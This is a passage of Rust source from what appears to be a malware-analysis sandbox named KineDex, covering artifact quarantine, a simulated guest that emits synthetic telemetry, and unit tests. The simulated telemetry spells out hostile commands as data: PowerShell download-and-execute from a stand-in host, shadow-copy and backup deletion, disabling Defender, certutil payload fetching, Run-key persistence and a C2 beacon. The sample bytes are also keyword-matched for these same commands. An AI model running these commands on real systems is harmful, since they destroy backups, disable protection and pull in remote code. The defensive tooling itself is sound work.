                                let art_dir = run_dir.join("artifacts");
                                if tokio::fs::create_dir_all(&art_dir).await.is_ok() {
                                    let safe_name = sanitize_quarantine_name(&file_name);
                                    let sha_prefix = &actual_sha[..actual_sha.len().min(12)];
                                    let q_name =
                                        format!("{sha_prefix}_{safe_name}.kinedex-quarantine");
                                    let q_path = art_dir.join(&q_name);
                                    let size_u64 = bytes.len() as u64;
                                    if tokio::fs::write(&q_path, bytes).await.is_ok() {
                                        quarantined.push(QuarantinedArtifact {
                                            file_name: safe_name,
                                            guest_path,
                                            sha256: actual_sha,
                                            size_bytes: size_u64,
                                            quarantine_rel_path: format!("artifacts/{q_name}"),
                                        });
                                    }
                                }
                            }
                        }
                    }
                    Ok(WireMessage::ConsoleOutput { stream, text }) => {
                        let single_line: String = text
                            .chars()
                            .map(|c| if c.is_control() { ' ' } else { c })
                            .take(MAX_CONSOLE_CHUNK_BYTES)
                            .collect();
                        let trimmed = single_line.trim();
                        if !trimmed.is_empty()
                            && console_bytes.saturating_add(trimmed.len()) <= MAX_CONSOLE_BYTES_PER_RUN
                        {
                            console_bytes += trimmed.len();
                            let tag = if stream.eq_ignore_ascii_case("stderr") {
                                "stderr"
                            } else {
                                "stdout"
                            };
                            console_lines.push(format!("[{tag}] {trimmed}"));
                        }
                    }
                    Ok(WireMessage::ExecutionFinished { exit_code: code, timed_out: guest_to, .. }) => {
                        exit_code = code;
                        timed_out |= guest_to;
                        break;
                    }
                    Ok(WireMessage::Heartbeat { .. }) => {}
                    Ok(_) => {}
                    Err(_) => break,
                }
            }
        }
    }

    while let Ok(ev) = sink_rx.try_recv() {
        emit_event(live_tx, OrchestratorEvent::TelemetryReceived(ev.clone()));
        collected.push(ev);
    }

    Ok(SessionResult {
        events: collected,
        screenshots,
        quarantined_artifacts: quarantined,
        console_lines,
        timed_out,
        exit_code,
    })
}

fn sanitize_quarantine_name(raw: &str) -> String {
    let base = Path::new(raw)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("dropped.bin");
    let cleaned: String = base
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_') {
                c
            } else {
                '_'
            }
        })
        .take(64)
        .collect();
    let trimmed = cleaned.trim_matches('.');
    if trimmed.is_empty() {
        "dropped.bin".to_string()
    } else {
        trimmed.to_string()
    }
}

async fn run_simulated_guest(
    host_addr: SocketAddr,
    dns_addr: Option<SocketAddr>,
    http_addr: Option<SocketAddr>,
) -> Result<(), Box<dyn std::error::Error + Send + Sync>> {
    let stream = TcpStream::connect(host_addr).await?;
    let (read_half, mut write_half) = stream.into_split();
    let mut reader = BufReader::new(read_half);

    write_frame(
        &mut write_half,
        &WireMessage::AgentHello {
            agent_version: env!("CARGO_PKG_VERSION").to_string(),
            os_arch: "x86_64-windows-sim".to_string(),
            hostname: "KINEDEX-DRYRUN-VM".to_string(),
        },
    )
    .await?;

    let _ack = read_frame(&mut reader).await?;
    let exec = read_frame(&mut reader).await?;

    let (file_name, payload_bytes, policy, root_guid) = match exec {
        WireMessage::ExecuteSample {
            file_name,
            payload_hex,
            policy,
            ..
        } => (
            file_name,
            decode_hex(&payload_hex).unwrap_or_default(),
            policy,
            uuid::Uuid::new_v4().to_string(),
        ),
        _ => return Ok(()),
    };
    let base_time = OffsetDateTime::now_utc();

    let fmt_offset = |secs: i64| -> String {
        (base_time + time::Duration::seconds(secs))
            .format(&Rfc3339)
            .unwrap_or_else(|_| "2026-11-24T00:00:00Z".to_string())
    };

    let mut events = vec![TelemetryEvent {
        timestamp: fmt_offset(0),
        kind: EventKind::ProcessStart,
        detail: format!("C:\\Sandbox\\{file_name}"),
        process_guid: Some(root_guid.clone()),
        parent_process_guid: None,
        pid: Some(4120),
        ppid: Some(820),
        origin: TelemetrySource::Simulator,
    }];

    let lower_name = file_name.to_ascii_lowercase();
    let is_demo_name = lower_name.contains("demo")
        || lower_name.contains("suspicious")
        || lower_name.contains("malware");

    let mut dns_hosts: Vec<String> = Vec::new();
    if is_demo_name {
        let child_guid = uuid::Uuid::new_v4().to_string();
        events.push(TelemetryEvent {
            timestamp: fmt_offset(1),
            kind: EventKind::FileWrite,
            detail: "C:\\Users\\Public\\AppData\\Local\\Temp\\payload_stage2.dll".to_string(),
            process_guid: Some(root_guid.clone()),
            parent_process_guid: None,
            pid: Some(4120),
            ppid: None,
            origin: TelemetrySource::Simulator,
        });
        events.push(TelemetryEvent {
            timestamp: fmt_offset(2),
            kind: EventKind::ProcessStart,
            detail: "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA"
                .to_string(),
            process_guid: Some(child_guid.clone()),
            parent_process_guid: Some(root_guid.clone()),
            pid: Some(5384),
            ppid: Some(4120),
            origin: TelemetrySource::Simulator,
        });
        events.push(TelemetryEvent {
            timestamp: fmt_offset(3),
            kind: EventKind::ProcessStart,
            detail: "image-load: C:\\Users\\Public\\AppData\\Local\\Temp\\payload_stage2.dll"
                .to_string(),
            process_guid: None,
            parent_process_guid: None,
            pid: Some(5384),
            ppid: Some(4120),
            origin: TelemetrySource::GuestEtw,
        });
        events.push(TelemetryEvent {
            timestamp: fmt_offset(4),
            kind: EventKind::ProcessStart,
            detail: "amsi-scan: Invoke-Expression ([Convert]::FromBase64String('SQBFAFgA'))"
                .to_string(),
            process_guid: None,
            parent_process_guid: None,
            pid: Some(5384),
            ppid: None,
            origin: TelemetrySource::GuestEtw,
        });
        events.push(TelemetryEvent {
            timestamp: fmt_offset(4),
            kind: EventKind::ProcessStart,
            detail: "ps-scriptblock: Invoke-Expression (New-Object Net.WebClient).DownloadString('http://tele.kinedex.local/stage2.ps1')"
                .to_string(),
            process_guid: None,
            parent_process_guid: None,
            pid: Some(5384),
            ppid: None,
            origin: TelemetrySource::GuestEtw,
        });
        events.push(TelemetryEvent {
            timestamp: fmt_offset(5),
            kind: EventKind::FileWrite,
            detail: r"named-pipe: \\.\pipe\kinedex_c2_pipe".to_string(),
            process_guid: Some(child_guid.clone()),
            parent_process_guid: None,
            pid: Some(5384),
            ppid: None,
            origin: TelemetrySource::GuestAgent,
        });
        events.push(TelemetryEvent {
            timestamp: fmt_offset(5),
            kind: EventKind::RegistryWrite,
            detail: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater = C:\\Users\\Public\\updater.exe"
                .to_string(),
            process_guid: Some(child_guid.clone()),
            parent_process_guid: None,
            pid: Some(5384),
            ppid: None,
            origin: TelemetrySource::Simulator,
        });
        events.push(TelemetryEvent {
            timestamp: fmt_offset(6),
            kind: EventKind::RegistryWrite,
            detail: "HKCU\\Software\\Microsoft\\Command Processor\\AutoRun = C:\\Users\\Public\\stage2.cmd"
                .to_string(),
            process_guid: Some(child_guid.clone()),
            parent_process_guid: None,
            pid: Some(5384),
            ppid: None,
            origin: TelemetrySource::GuestAgent,
        });
        events.push(TelemetryEvent {
            timestamp: fmt_offset(6),
            kind: EventKind::ProcessStart,
            detail: "ps-module: Invoke-WebRequest -Uri http://tele.kinedex.local/payload"
                .to_string(),
            process_guid: None,
            parent_process_guid: None,
            pid: Some(5384),
            ppid: None,
            origin: TelemetrySource::GuestEtw,
        });
        events.push(TelemetryEvent {
            timestamp: fmt_offset(7),
            kind: EventKind::RegistryWrite,
            detail: "service-create: KineDexDemoSvc".to_string(),
            process_guid: Some(child_guid.clone()),
            parent_process_guid: None,
            pid: Some(5384),
            ppid: None,
            origin: TelemetrySource::GuestAgent,
        });
        events.push(TelemetryEvent {
            timestamp: fmt_offset(7),
            kind: EventKind::NetworkConnection,
            detail: "raw-ip-socket: 198.51.100.77:4444 pid=5384".to_string(),
            process_guid: Some(child_guid.clone()),
            parent_process_guid: None,
            pid: Some(5384),
            ppid: None,
            origin: TelemetrySource::GuestAgent,
        });
        events.push(TelemetryEvent {
            timestamp: fmt_offset(7),
            kind: EventKind::NetworkConnection,
            detail: "ws-upgrade: GET /ws-c2 HTTP/1.1 host=tele.kinedex.local".to_string(),
            process_guid: Some(child_guid),
            parent_process_guid: None,
            pid: Some(5384),
            ppid: None,
            origin: TelemetrySource::HostNetworkSink,
        });
        dns_hosts.push("tele.kinedex.local".to_string());
    } else {
        // Inspect payload indicators (read-only) to simulate behavior strictly matching the sample.
        let ind = extract_static_indicators(&payload_bytes);
        let external_urls: Vec<&String> = ind
            .urls
            .iter()
            .filter(|u| !is_benign_toolchain_url(u))
            .collect();

        let mut offset = 1i64;
        let mut next_pid = 5100u32;

        if bytes_contain_ascii_ci(&payload_bytes, b"vssadmin")
            && bytes_contain_ascii_ci(&payload_bytes, b"shadow")
        {
            events.push(TelemetryEvent {
                timestamp: fmt_offset(offset),
                kind: EventKind::ProcessStart,
                detail: "vssadmin.exe delete shadows /all /quiet".to_string(),
                process_guid: Some(uuid::Uuid::new_v4().to_string()),
                parent_process_guid: Some(root_guid.clone()),
                pid: Some(next_pid),
                ppid: Some(4120),
                origin: TelemetrySource::Simulator,
            });
            offset += 1;
            next_pid += 4;
        }

        if bytes_contain_ascii_ci(&payload_bytes, b"wbadmin")
            && bytes_contain_ascii_ci(&payload_bytes, b"delete")
        {
            events.push(TelemetryEvent {
                timestamp: fmt_offset(offset),
                kind: EventKind::ProcessStart,
                detail: "wbadmin delete catalog -quiet".to_string(),
                process_guid: Some(uuid::Uuid::new_v4().to_string()),
                parent_process_guid: Some(root_guid.clone()),
                pid: Some(next_pid),
                ppid: Some(4120),
                origin: TelemetrySource::Simulator,
            });
            offset += 1;
            next_pid += 4;
        }

        if bytes_contain_ascii_ci(&payload_bytes, b"set-mppreference")
            || bytes_contain_ascii_ci(&payload_bytes, b"disablerealtimemonitoring")
        {
            events.push(TelemetryEvent {
                timestamp: fmt_offset(offset),
                kind: EventKind::ProcessStart,
                detail: "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true"
                    .to_string(),
                process_guid: Some(uuid::Uuid::new_v4().to_string()),
                parent_process_guid: Some(root_guid.clone()),
                pid: Some(next_pid),
                ppid: Some(4120),
                origin: TelemetrySource::Simulator,
            });
            offset += 1;
            next_pid += 4;
        }

        if bytes_contain_ascii_ci(&payload_bytes, b"powershell")
            && (bytes_contain_ascii_ci(&payload_bytes, b"-encodedcommand")
                || bytes_contain_ascii_ci(&payload_bytes, b" -enc "))
        {
            events.push(TelemetryEvent {
                timestamp: fmt_offset(offset),
                kind: EventKind::ProcessStart,
                detail: "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA"
                    .to_string(),
                process_guid: Some(uuid::Uuid::new_v4().to_string()),
                parent_process_guid: Some(root_guid.clone()),
                pid: Some(next_pid),
                ppid: Some(4120),
                origin: TelemetrySource::Simulator,
            });
            offset += 1;
            next_pid += 4;
        }

        if bytes_contain_ascii_ci(&payload_bytes, b"certutil")
            && bytes_contain_ascii_ci(&payload_bytes, b"urlcache")
        {
            let target_url = external_urls
                .first()
                .map(|s| s.as_str())
                .unwrap_or("http://payload.local/stage2.bin");
            let cert_guid = uuid::Uuid::new_v4().to_string();
            events.push(TelemetryEvent {
                timestamp: fmt_offset(offset),
                kind: EventKind::ProcessStart,
                detail: format!("certutil.exe -urlcache -split -f {target_url} stage2.bin"),
                process_guid: Some(cert_guid.clone()),
                parent_process_guid: Some(root_guid.clone()),
                pid: Some(next_pid),
                ppid: Some(4120),
                origin: TelemetrySource::Simulator,
            });
            offset += 1;
            events.push(TelemetryEvent {
                timestamp: fmt_offset(offset),
                kind: EventKind::FileWrite,
                detail: "C:\\Users\\Public\\AppData\\Local\\Temp\\payload_stage2.dll".to_string(),
                process_guid: Some(cert_guid),
                parent_process_guid: None,
                pid: Some(next_pid),
                ppid: None,
                origin: TelemetrySource::Simulator,
            });
            offset += 1;
        }

        if bytes_contain_ascii_ci(&payload_bytes, b"currentversion\\run") {
            events.push(TelemetryEvent {
                timestamp: fmt_offset(offset),
                kind: EventKind::RegistryWrite,
                detail: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\KineDexTest = C:\\Users\\Public\\updater.exe"
                    .to_string(),
                process_guid: Some(root_guid),
                parent_process_guid: None,
                pid: Some(4120),
                ppid: None,
                origin: TelemetrySource::Simulator,
            });
        }

        let mut unique_hosts = BTreeSet::new();
        for url in external_urls {
            if let Some(host) = extract_url_host(url)
                && !host.chars().all(|c| c.is_ascii_digit() || c == '.')
                && unique_hosts.insert(host.clone())
            {
                dns_hosts.push(host);
                if dns_hosts.len() >= 5 {
                    break;
                }
            }
        }
    }

    let has_dropped_dll = events
        .iter()
        .any(|e| e.kind == EventKind::FileWrite && e.detail.contains("payload_stage2.dll"));

    write_frame(&mut write_half, &WireMessage::TelemetryBatch { events }).await?;

    // Exercise the real Host-side UDP DNS sinkhole only for domains triggered by this sample.
    if let Some(dns_target) = dns_addr
        && !dns_hosts.is_empty()
    {
        let sock = tokio::net::UdpSocket::bind("127.0.0.1:0").await?;
        for (idx, host) in dns_hosts.iter().enumerate() {
            if let Some(query) = build_dns_a_query(host, 0xaa00u16.wrapping_add(idx as u16)) {
                let _ = sock.send_to(&query, dns_target).await;
                tokio::time::sleep(std::time::Duration::from_millis(8)).await;
            }
        }
        tokio::time::sleep(std::time::Duration::from_millis(90)).await;
    }

    if is_demo_name && let Some(http_target) = http_addr {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        if let Ok(mut http_stream) = TcpStream::connect(http_target).await {
            let req_bytes = b"POST /checkin HTTP/1.1\r\nHost: tele.kinedex.local\r\nUser-Agent: DropperAgent/1.8\r\nAuthorization: Bearer simtoken\r\nCookie: sid=kdx18\r\nContent-Length: 14\r\nConnection: close\r\n\r\nstatus=beacon\n";
            let _ = http_stream.write_all(req_bytes).await;
            let _ = http_stream.flush().await;
            let mut reply = [0u8; 256];
            let _ = tokio::time::timeout(
                std::time::Duration::from_millis(200),
                http_stream.read(&mut reply),
            )
            .await;
        }
        tokio::time::sleep(std::time::Duration::from_millis(60)).await;
    }

    if policy.collect_artifacts && has_dropped_dll {
        let stub = b"KINEDEX-DRYRUN-QUARANTINE-STUB";
        write_frame(
            &mut write_half,
            &WireMessage::DroppedArtifact {
                file_name: "payload_stage2.dll".to_string(),
                guest_path: r"C:\Users\Public\AppData\Local\Temp\payload_stage2.dll".to_string(),
                sha256: compute_sha256_hex(stub),
                size_bytes: stub.len() as u64,
                data_hex: encode_hex(stub),
            },
        )
        .await?;
    }

    if policy.capture_screenshots {
        let preview_bmp = build_synthetic_preview_bmp();
        write_frame(
            &mut write_half,
            &WireMessage::ScreenshotFrame {
                sequence: 1,
                timestamp: fmt_offset(1),
                width: 320,
                height: 180,
                mime_type: "image/bmp".to_string(),
                data_hex: encode_hex(&preview_bmp),
            },
        )
        .await?;
    }

    if is_demo_name {
        for (stream, text) in [
            (
                "stdout",
                "[stager] unpacking stage2 payload -> Temp\\payload_stage2.dll",
            ),
            (
                "stderr",
                "[ps] warning: AMSI bypass heuristic triggered in dry-run simulation",
            ),
        ] {
            write_frame(
                &mut write_half,
                &WireMessage::ConsoleOutput {
                    stream: stream.to_string(),
                    text: text.to_string(),
                },
            )
            .await?;
        }
    }

    write_frame(
        &mut write_half,
        &WireMessage::ExecutionFinished {
            exit_code: Some(0),
            timed_out: false,
            error: None,
        },
    )
    .await?;

    Ok(())
}

fn build_synthetic_preview_bmp() -> Vec<u8> {
    let w = 320u32;
    let h = 180u32;
    let mut rgb = vec![0u8; (w as usize) * (h as usize) * 3];
    for y in 0..h as usize {
        for x in 0..w as usize {
            let idx = (y * (w as usize) + x) * 3;
            let border = x < 2 || x >= (w as usize - 2) || y < 2 || y >= (h as usize - 2);
            let title_bar = (6..22).contains(&y) && (8..312).contains(&x);
            let terminal_line =
                matches!(y, 38..=40 | 56..=58 | 74..=76 | 92..=94) && (18..240).contains(&x);
            let [r, g, b] = if border {
                [0x28, 0xff, 0x73]
            } else if title_bar {
                [0x0d, 0x26, 0x16]
            } else if terminal_line {
                [0x24, 0xd8, 0x62]
            } else {
                [0x05, 0x08, 0x06]
            };
            rgb[idx] = r;
            rgb[idx + 1] = g;
            rgb[idx + 2] = b;
        }
    }
    encode_rgb24_bmp(w, h, &rgb)
}

fn build_dns_a_query(host: &str, tx_id: u16) -> Option<Vec<u8>> {
    if host.is_empty() || host.len() > 253 {
        return None;
    }
    let mut query = Vec::with_capacity(host.len() + 18);
    query.extend_from_slice(&tx_id.to_be_bytes());
    query.extend_from_slice(&[0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]);
    for label in host.split('.') {
        if label.is_empty() || label.len() > 63 || !label.is_ascii() {
            return None;
        }
        query.push(label.len() as u8);
        query.extend_from_slice(label.as_bytes());
    }
    query.push(0x00);
    query.extend_from_slice(&[0x00, 0x01, 0x00, 0x01]);
    Some(query)
}

/// Compute lowercase hex SHA-256 of raw bytes without executing anything.
pub fn compute_sha256_hex(bytes: &[u8]) -> String {
    let mut hasher = Sha256::new();
    hasher.update(bytes);
    encode_hex(&hasher.finalize())
}

/// Hash a file on disk for GUI/CLI preview without running it.
pub fn hash_file_sync(path: &Path) -> Result<(String, usize), std::io::Error> {
    let data = std::fs::read(path)?;
    let sha = compute_sha256_hex(&data);
    Ok((sha, data.len()))
}

#[cfg(test)]
mod tests {
    use super::*;
    use kinedex_ecosystem::validate_vespdex_capture;

    #[tokio::test]
    async fn dry_run_produces_valid_vespdex_capture() {
        let temp = tempfile::tempdir().unwrap();
        let fake_sample = temp.path().join("suspicious_test.exe");
        tokio::fs::write(&fake_sample, b"MZ-not-a-real-pe-just-bytes")
            .await
            .unwrap();

        let (tx, mut rx) = broadcast::channel(64);
        let req = AnalysisRequest::dry_run_default(fake_sample, temp.path().join("out"));
        let outcome = Orchestrator::run(req, Some(tx)).await.unwrap();

        assert!(outcome.capture_path.exists());
        assert!(outcome.event_count >= 7);
        assert!(outcome.report.dynamic_profile.is_some());
        assert!(
            outcome
                .report
                .findings
                .iter()
                .any(|f| f.rule_id == "KDX-DYN-060")
        );
        assert!(
            outcome
                .report
                .findings
                .iter()
                .any(|f| f.rule_id == "KDX-DYN-061")
        );
        assert!(
            outcome
                .report
                .findings
                .iter()
                .any(|f| f.rule_id == "KDX-DYN-062")
        );
        assert!(!outcome.screenshots.is_empty());
        assert!(outcome.screenshots[0].is_file());
        assert!(!outcome.quarantined_artifacts.is_empty());
        assert!(
            outcome
                .console_log_path
                .as_ref()
                .is_some_and(|p| p.is_file())
        );
        let run_dir = outcome.html_report_path.parent().unwrap();
        let console_txt = std::fs::read_to_string(run_dir.join("console-output.log")).unwrap();
        assert!(console_txt.contains("[stdout]"));
        assert!(run_dir.join("artifacts").join("manifest.json").is_file());
        assert!(
            run_dir
                .join(&outcome.quarantined_artifacts[0].quarantine_rel_path)
                .is_file()
        );
        validate_vespdex_capture(&outcome.capture).unwrap();

        let mut saw_completed = false;
        while let Ok(ev) = rx.try_recv() {
            if matches!(ev, OrchestratorEvent::Completed(_)) {
                saw_completed = true;
            }
        }
        assert!(saw_completed);
    }

    #[tokio::test]
    async fn pre_cancelled_run_aborts_cleanly() {
        let temp = tempfile::tempdir().unwrap();
        let fake_sample = temp.path().join("cancelled.exe");
        tokio::fs::write(&fake_sample, b"MZ-cancel-test")
            .await
            .unwrap();

        let (cancel_handle, cancel_rx) = cancellation_pair();
        cancel_handle.cancel();

        let (tx, mut rx) = broadcast::channel(32);
        let req = AnalysisRequest::dry_run_default(fake_sample, temp.path().join("out"));
        let res = Orchestrator::run_cancellable(req, Some(tx), Some(cancel_rx)).await;
        assert!(matches!(res, Err(OrchestratorError::Cancelled)));

        let mut saw_cancelled = false;
        while let Ok(ev) = rx.try_recv() {
            if matches!(ev, OrchestratorEvent::Cancelled) {
                saw_cancelled = true;
            }
        }
        assert!(saw_cancelled);
    }

    #[tokio::test]
    async fn dry_run_clean_sample_has_zero_risk() {
        let temp = tempfile::tempdir().unwrap();
        let clean_sample = temp.path().join("clean_app.exe");
        tokio::fs::write(
            &clean_sample,
            b"KineDex clean binary fixture without indicators",
        )
        .await
        .unwrap();

        let req = AnalysisRequest::dry_run_default(clean_sample, temp.path().join("out"));
        let outcome = Orchestrator::run(req, None).await.unwrap();

        assert_eq!(outcome.event_count, 1);
        assert_eq!(outcome.report.risk_score, 0);
        assert!(outcome.report.findings.is_empty());
        assert!(outcome.console_log_path.is_none());

        // Re-running clean sample clears any stale screenshots/logs placed in its run dir.
        let run_dir = outcome.html_report_path.parent().unwrap().to_path_buf();
        tokio::fs::write(run_dir.join("console-output.log"), "stale")
            .await
            .unwrap();
        let second_req = AnalysisRequest::dry_run_default(
            temp.path().join("clean_app.exe"),
            temp.path().join("out"),
        );
        let second = Orchestrator::run(second_req, None).await.unwrap();
        assert!(!run_dir.join("console-output.log").exists());
        assert!(second.console_log_path.is_none());
    }

    #[test]
    fn resolve_sinkhole_config_derives_host_only_ports_for_real_vms() {
        let mut req =
            AnalysisRequest::dry_run_default(PathBuf::from("sample.exe"), PathBuf::from("./runs"));
        let dry_cfg = resolve_sinkhole_config(&req, None);
        assert_eq!(dry_cfg.sinkhole_ip, std::net::Ipv4Addr::LOCALHOST);
        assert!(dry_cfg.tls_bind_addr.is_none());

        req.backend = VmBackendKind::HyperV;
        req.agent_listen_addr = SocketAddr::from(([192, 168, 56, 1], 9440));
        let hv_cfg = resolve_sinkhole_config(&req, Some(PathBuf::from("out.pcap")));
        assert_eq!(
            hv_cfg.dns_bind_addr,
            SocketAddr::from(([192, 168, 56, 1], 53))
        );
        assert_eq!(
            hv_cfg.http_bind_addr,
            SocketAddr::from(([192, 168, 56, 1], 80))
        );
        assert_eq!(
            hv_cfg.tls_bind_addr,
            Some(SocketAddr::from(([192, 168, 56, 1], 443)))
        );
        assert_eq!(
            hv_cfg.dot_bind_addr,
            Some(SocketAddr::from(([192, 168, 56, 1], 853)))
        );
        assert!(dry_cfg.dot_bind_addr.is_none());
        assert_eq!(hv_cfg.sinkhole_ip, std::net::Ipv4Addr::new(192, 168, 56, 1));
    }

    #[tokio::test]
    async fn resolve_vm_config_for_qemu_wires_guest_forwards() {
        let (sink_tx, _sink_rx) = mpsc::channel(8);
        let sink = start_sinkhole(
            SinkholeConfig {
                mode: NetworkMode::HostOnlySinkhole,
                tls_bind_addr: Some(SocketAddr::from(([127, 0, 0, 1], 0))),
                ..Default::default()
            },
            sink_tx,
        )
        .await
        .expect("start sinkhole");

        let mut req =
            AnalysisRequest::dry_run_default(PathBuf::from("sample.exe"), PathBuf::from("./runs"));
        req.backend = VmBackendKind::Qemu;
        let agent_addr = SocketAddr::from(([127, 0, 0, 1], 9445));
        let eff = resolve_vm_config_for_session(&req, agent_addr, &sink);
        assert!(
            eff.qemu_guest_forwards
                .iter()
                .any(|f| f == "tcp:10.0.2.2:9440-tcp:127.0.0.1:9445")
        );
        assert!(
            eff.qemu_guest_forwards
                .iter()
                .any(|f| f.starts_with("tcp:10.0.2.2:80-tcp:127.0.0.1:"))
        );
        assert!(
            eff.qemu_guest_forwards
                .iter()
                .any(|f| f.starts_with("tcp:10.0.2.2:443-tcp:127.0.0.1:"))
        );
        sink.shutdown();
    }

    #[test]
    fn apply_suite_correlation_updates_report_for_manual_and_auto_runs() {
        let sha = "a".repeat(64);
        let mut report = analyze_telemetry("case-suite-test", &sha, b"sample-bytes", &[]);
        assert!(!apply_suite_correlation(&mut report, &sha, None, None));
        assert!(report.suite_correlation.is_none());

        let banshee_raw = r#"{"sample_sha256":"","iocs":[{"kind":"domain","value":"evil.local","first_line":1}]}"#;
        let banshee = kinedex_ecosystem::parse_banshee_summary(banshee_raw).unwrap();
        let asph_raw = format!(
            r#"{{"hashes":{{"sha256":"{}"}},"yaraCoverage":"native-complete","analysis":{{"threatScore":60,"threatLevel":"high","mitreTechniques":["T1059.001"]}},"yaraResults":[{{"ruleName":"Test_Rule"}}]}}"#,
            sha.to_ascii_uppercase()
        );
        let asph = kinedex_ecosystem::parse_asphdex_static_summary(&asph_raw).unwrap();

        assert!(apply_suite_correlation(
            &mut report,
            &sha,
            Some(&banshee),
            Some(&asph),
        ));
        let corr = report.suite_correlation.as_ref().expect("correlation set");
        assert!(corr.sha256_verified);
        assert_eq!(corr.banshee_ioc_count, 1);
        assert_eq!(corr.asphdex_yara_hits, vec!["Test_Rule".to_string()]);
        assert_eq!(
            corr.asphdex_yara_coverage.as_deref(),
            Some("native-complete")
        );
        assert_eq!(corr.asphdex_mitre_techniques, vec!["T1059.001".to_string()]);
        assert!(!corr.asphdex_behavior_attached);
        assert!(corr.combined_score > 0);

        let vsum = VespDexBehaviorSummary {
            case_id: Some("case-suite-test".to_string()),
            sample_sha256: Some(sha.clone()),
            event_count: 14,
            unattributed_events: 2,
            process_count: 3,
        };
        let asph_with_beh_raw = format!(
            r#"{{"hashes":{{"sha256":"{}"}},"behaviorObservation":{{"caseId":"case-suite-test"}},"yaraCoverage":"native-complete","analysis":{{"threatScore":65,"threatLevel":"high","mitreTechniques":["T1059.001"]}},"yaraResults":[{{"ruleName":"Test_Rule"}}]}}"#,
            sha
        );
        let asph_with_beh =
            kinedex_ecosystem::parse_asphdex_static_summary(&asph_with_beh_raw).unwrap();
        assert!(apply_suite_correlation_with_context(
            &mut report,
            &sha,
            Some(&vsum),
            Some(&banshee),
            true,
            Some(&asph_with_beh),
        ));
        let corr2 = report.suite_correlation.as_ref().expect("correlation2");
        assert!(corr2.asphdex_behavior_attached);
        assert!(corr2.banshee_behavior_mode);
        assert_eq!(corr2.vespdex_event_count, Some(14));
        assert_eq!(corr2.vespdex_unattributed_events, Some(2));

        let dir = tempfile::tempdir().unwrap();
        let json_path = dir.path().join("kinedex-report.json");
        let html_path = dir.path().join("report.html");
        persist_report_files(&report, &[], &json_path, &html_path).unwrap();
        let persisted_json = std::fs::read_to_string(&json_path).unwrap();
        assert!(persisted_json.contains("suiteCorrelation"));
        assert!(persisted_json.contains("asphdexBehaviorAttached"));
        assert!(persisted_json.contains("Test_Rule"));
        let persisted_html = std::fs::read_to_string(&html_path).unwrap();
        assert!(persisted_html.contains("AsphDex --behavior: Bağlı"));
        assert!(persisted_html.contains("Test_Rule"));
    }

    #[test]
    fn replay_capture_file_analyzes_offline_and_persists_outputs() {
        let dir = tempfile::tempdir().unwrap();
        let cap_path = dir.path().join("capture.json");
        let out_dir = dir.path().join("replay-out");
        let sha = "b".repeat(64);
        let cap = serde_json::json!({
            "schemaVersion": 1,
            "caseId": "offline-replay",
            "sampleSha256": sha,
            "source": "vespdex",
            "events": [
                { "timestamp": "2026-11-30T08:00:00Z", "kind": "process-start", "detail": "ps-module: CommandInvocation(Invoke-WebRequest): http://c2.invalid/p" },
                { "timestamp": "2026-11-30T08:00:05Z", "kind": "registry-write", "detail": "service-create: EvilSvc" },
                { "timestamp": "2026-11-30T08:00:10Z", "kind": "network-connection", "detail": "ws-upgrade: ws.c2.invalid/sock (127.0.0.1:80)" }
            ]
        });
        std::fs::write(&cap_path, serde_json::to_vec(&cap).unwrap()).unwrap();

        let report =
            replay_capture_file(&cap_path, Some(&out_dir), Some("custom-replay-case")).unwrap();
        assert_eq!(report.case_id, "custom-replay-case");
        assert!(report.findings.iter().any(|f| f.rule_id == "KDX-DYN-070"));
        assert!(report.findings.iter().any(|f| f.rule_id == "KDX-DYN-071"));
        assert!(report.findings.iter().any(|f| f.rule_id == "KDX-NET-011"));
        assert!(out_dir.join("kinedex-report.json").is_file());
        assert!(out_dir.join("report.html").is_file());
    }
}
